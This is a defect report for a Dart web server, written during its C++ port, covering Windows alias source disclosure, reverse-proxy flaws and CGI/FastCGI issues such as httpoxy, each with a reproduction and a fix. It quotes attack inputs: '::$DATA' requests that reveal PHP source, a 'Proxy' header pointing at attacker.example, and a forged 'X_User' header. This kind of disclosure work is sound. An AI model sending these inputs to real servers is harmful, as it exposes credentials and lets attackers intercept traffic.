# Defects found in dart-apache during the C++ port

These defects were found in `dart-apache` (the Dart web server) while porting
it to cpp-apache. The Dart code is not changed by the port. Defects in the
Dart QUIC stack are tracked separately in
[cpp-quiche/docs/dart-quiche-defects.md](../../cpp-quiche/docs/dart-quiche-defects.md)
(D1-D28).

| # | Severity | Area | Summary |
|---|---|---|---|
| A1 | High | Request resolver (Windows) | PHP source is served as a static file through Windows name aliases (`app.php::$DATA`, `app.php.`) |
| A2 | Medium | Reverse proxy | Route prefixes match inside a path segment: `--proxy=/api=...` also proxies `/apix`, `/api-internal` |
| A3 | Medium | Reverse proxy | Fields named by `Connection` are forwarded both ways (only a fixed hop-by-hop list is dropped) |
| A4 | Low | Reverse proxy | The 502 page discloses the upstream address and the OS error text |
| A5 | Low | Reverse proxy | An upstream failure after the response head was sent throws `Bad state: Header already sent`; received body bytes are dropped |
| A6 | Medium | Reverse proxy | No upstream response timeout: a silent upstream holds the request (and its worker resources) indefinitely |
| A7 | High | Reverse proxy | gzip responses are decompressed but still labelled `Content-Encoding: gzip`, so clients cannot decode them |
| A8 | Medium | Reverse proxy | Upstream TLS certificates are never verified (`badCertificateCallback` returns true for every upstream) |
| A9 | High | CGI / FastCGI | httpoxy: a `Proxy` request header becomes `HTTP_PROXY`, the outbound proxy setting of PHP HTTP clients (CVE-2016-5385) |
| A10 | Medium | CGI / FastCGI | `X_User` becomes `HTTP_X_USER` just like `X-User`, so clients can forge fields a front end strips or sets |
| A11 | Medium | CGI / FastCGI | Request bodies without Content-Length (chunked HTTP/1.1, HTTP/3) reach PHP empty: no `CONTENT_LENGTH`, so `$_POST` and `php://input` are empty |
| A12 | Low | CGI / FastCGI | A client that aborts an upload leaves the script running on a truncated body that it treats as complete |

## A1. PHP source disclosure through Windows name aliases

**Location:** `lib/src/request_resolver.dart`, `RequestResolver.resolve`
(lines 87-154). A segment is treated as a PHP script only if its name ends
with `.php`, and otherwise `FileSystemEntity.typeSync` decides whether it is
a static file.

**Evidence:** on Windows, the file system opens `app.php` for several other
names:

- `app.php::$DATA` (the file's default alternate data stream);
- `app.php.` (Win32 strips trailing dots, and trailing spaces);
- case variants (handled: the check lower-cases the name).

None of the first two ends with `.php`, so the resolver returns
`Resolution.staticFile` and the static handler sends the file's bytes.
Reproduced against an unmodified dart-apache (`dart run bin/dart_apache.dart
--root=DIR`, PHP 8.3 php-cgi) with `curl --path-as-is`:

| Request | Response |
|---|---|
| `GET /app.php` | 200, the script's output (`secret`) |
| `GET /app.php::$DATA` | 200 `application/octet-stream`, the PHP source |
| `GET /app.php.` | 200 `application/octet-stream`, the PHP source |
| `GET /app.php%20` | 404 (not reproduced) |

**Impact:** anyone can read the source of every PHP file on a Windows
deployment, including configuration files with database credentials and
application secrets (`wp-config.php`, Laravel's `config/*.php` when under
the root). This is the classic IIS `::$DATA` vulnerability.

**Suggested fix:** on Windows, refuse path segments that contain `:` or
`\`, and those ending in `.` or space; also refuse reserved device names
(`CON`, `NUL`, `COM1`, ...). Decide script handling on the name the file
system resolves, not the requested name.

**cpp-apache:** `resolver.cpp` refuses `:` and `\` (403) and trailing
dots, trailing spaces and device names (404) on Windows. Covered by the
"Resolver refuses traversal, hidden files and aliases" test.

## Reverse proxy (A2-A8)

**Location:** `lib/src/proxy/reverse_proxy.dart` (`ReverseProxyHandler`)
and the route parsing in `lib/src/config.dart`. A2-A7 were reproduced
against an unmodified dart-apache (`dart run bin/dart_apache.dart
--proxy=/api=http://127.0.0.1:UP --proxy=/down=http://127.0.0.1:DEAD`) with
a scripted Python upstream and raw HTTP/1.1 requests.

### A2. Prefixes match inside a path segment

`routeFor` uses `path.startsWith(route.pathPrefix)`. `GET /apix` returned
200 from the `/api` upstream, which saw `path=/apix`. A deployment that
proxies `/api` to an internal service also exposes `/api-admin`,
`/apiv0` and so on, which the operator meant for the document root or
another route.

**cpp-apache:** a prefix matches whole segments (`/api`, `/api/...`), or
anything below a prefix that ends with `/`. Paths with `.` or `..`
segments get 400 on proxy routes, so `/api/../admin` cannot reach the
upstream as `/admin`.

### A3. Connection-nominated fields are forwarded

Only a fixed list (`connection`, `keep-alive`, `te`, ...) is dropped. RFC
9110 section 7.6.1 also makes every field named in `Connection`
hop-by-hop. With `Connection: close, x-private` and `X-Private:
internal-token`, the upstream received `x-private: internal-token`; the
upstream's `Connection: x-hop` / `X-Hop` reached the client.
`Proxy-Connection` is not dropped either.

**cpp-apache:** drops the fixed list, `Proxy-Connection`, and every
`Connection` option, in both directions.

### A4. The 502 page discloses internal details

`_badGateway` puts the exception text in the page: `connect to
http://127.0.0.1:60700 failed: The remote computer refused the network
connection`. The upstream's address and the server's OS go to any client.

**cpp-apache:** a generic 502 (504 for timeouts); the details go to the
error log.

### A5. Failures after the head was sent

The upstream sent `content-length: 100` and 10 bytes, then closed. The
`HttpException` handler calls `_badGateway`, whose `setStatus` throws `Bad
state: Header already sent` (logged with a stack trace). The client got the
200 head and none of the 10 bytes.

**cpp-apache:** once the head is sent, a failure aborts the response
(connection close without the chunked terminator, or a QUIC stream reset),
so the client sees a truncated response; the bytes received are still
delivered.

### A6. No upstream response timeout

Only `connectionTimeout` (10 s) is set. An upstream that accepts the
request and never answers kept the client waiting for the whole 30 s test
(the upstream slept 40 s), with no limit in the code.

**cpp-apache:** `--proxy-timeout` (default 60 s) for connect and for each
period without progress; 504 before the head, abort after.

### A7. gzip responses are corrupted

`HttpClient.autoUncompress` is on (the default), and the client adds
`Accept-Encoding: gzip` to every upstream request, even when the browser
did not send one. It decompresses the upstream's gzip body, but the
`Content-Encoding: gzip` field is copied to the response. The client then
receives plain bytes labelled gzip:

```text
content-encoding: gzip
...
40
compressed body
compressed body ...
```

A browser fails with `ERR_CONTENT_DECODING_FAILED`. Almost every
application framework compresses text responses, so this breaks typical
proxied apps whenever they compress.

**cpp-apache:** bodies pass through byte for byte with their
`Content-Encoding`, and only the client's own `Accept-Encoding` is
forwarded. The interop gate checks a gzip response over HTTP/3.

### A8. Upstream certificates are not verified

The constructor sets `_client.badCertificateCallback = (_, _, _) => true`
("dev upstreams") for every route, so an `https://` upstream is accepted
with any certificate and the proxied traffic can be intercepted. Found by
reading the code.

**cpp-apache:** HTTPS upstreams are rejected at startup for now; when
they are added, verification will be on by default.

### Notes

- HTTP/3 requests whose DATA disagrees with their `Content-Length` are not
  rejected by the Dart (or C++) HTTP/3 layer (RFC 9114 section 4.1.2).
  dart-apache is not exploitable here, because `HttpClient` enforces the
  declared length. A proxy that copies bytes to a pooled HTTP/1.1
  connection would be open to request smuggling. cpp-apache's proxy
  enforces the length itself, and never writes past it.

## CGI and FastCGI (A9-A12)

**Location:** `lib/src/php/cgi_params.dart` (`buildCgiParams`), shared by
`cgi_backend.dart` (php-cgi) and `fastcgi.dart` (php-fpm). A9-A11 were
reproduced against an unmodified dart-apache (`dart run
bin/dart_apache.dart --root=DIR`, PHP 8.3 php-cgi) with a script printing
`getenv('HTTP_PROXY')`, `$_SERVER['HTTP_X_USER']`, `CONTENT_LENGTH`,
`php://input` and `$_POST`.

### A9. httpoxy

Every request field becomes `HTTP_<NAME>`, so `Proxy:
http://attacker.example:8080` arrives as
`HTTP_PROXY='http://attacker.example:8080'`. Guzzle, curl wrappers and many
other HTTP clients read `HTTP_PROXY` from the environment as their outbound
proxy, so any request the PHP application makes (payment APIs, OAuth token
exchanges) goes through the attacker with its credentials (CVE-2016-5385
and related CVEs).

**cpp-apache:** the `Proxy` field is never passed (as Apache and nginx do
since 2016).

### A10. Underscore field names collide with hyphenated ones

The name mapping (`toUpperCase().replaceAll('-', '_')`) sends both
`X-User` and `X_User` to `HTTP_X_USER`. A request with only `X_User: admin`
arrived as `HTTP_X_USER='admin'`. When a front end (an authenticating proxy,
a CDN) strips or sets `X-User`, it does not touch `X_User`, so clients can
forge the variable the application trusts.

**cpp-apache:** fields whose names have anything but letters, digits and
`-` are not passed (Apache 2.4 and nginx's default
`underscores_in_headers off` do the same).

### A11. Bodies without Content-Length are lost

`CONTENT_LENGTH` is set only when the request declared one. A chunked POST
(`a=1&b=2`) arrived with `CONTENT_LENGTH=NULL`, an empty `php://input` and
an empty `$_POST`; the same body with `Content-Length: 7` worked. php-cgi
and php-fpm read the body only up to `CONTENT_LENGTH`. HTTP/3 requests need
no Content-Length either (the stream end marks the body end), so uploads
from HTTP/3 clients that omit it, and `fetch()` with streamed bodies, are
silently dropped.

**cpp-apache:** a body of unknown length is read first (up to
`--max-body`) and passed with its exact `CONTENT_LENGTH`. A declared
length is enforced: a body that differs from it gets 400 and never reaches
the script.

### A12. Aborted uploads still run (code review)

`exchange.body.pipe(process.stdin).catchError((_) {})` (CGI) and the
`catch` in `_pumpStdin` (FastCGI, which then sends the empty STDIN record)
end the script's input normally when the client goes away. The script runs
on a truncated body that it takes as complete; PHP parses it into `$_POST`
and the application may act on half a form.

**cpp-apache:** a client that goes away kills the CGI process (and its
job) or aborts the FastCGI request, so the script never sees a truncated
body as complete.

## Intentional differences (not defects)

- **Symlinks and junctions leaving the document root:** dart-apache checks
  containment lexically, so it follows them, as Apache with `FollowSymLinks`
  and nginx do by default. cpp-apache resolves the real path (on Windows with
  `GetFinalPathNameByHandleW`, since MinGW's `std::filesystem::canonical`
  does not resolve junctions) and refuses targets outside the root.
- **PHP without a configured handler:** dart-apache always runs `.php`
  through `php-cgi` by default and lists `index.php` first in DirectoryIndex.
  cpp-apache runs scripts only with an explicit mapping (`--php-cgi`,
  `--php-fpm`, `--cgi`, `--fastcgi`). Without one, `index.php` is not an
  index, and `.php`, `.phtml` and `.phar` files get 403, so a deployment that
  forgot its PHP handler does not publish its code.
- **Script output without a head:** dart-apache sends output that has no
  header block as a 200 body. cpp-apache answers 502, as Apache ("premature
  end of script headers") and nginx do, and logs the script's stderr.
- **FastCGI connections:** dart-apache opens one connection per request.
  cpp-apache does the same by default (like nginx), and keeps up to N with
  `--fastcgi-pool=N` (`FCGI_KEEP_CONN`).
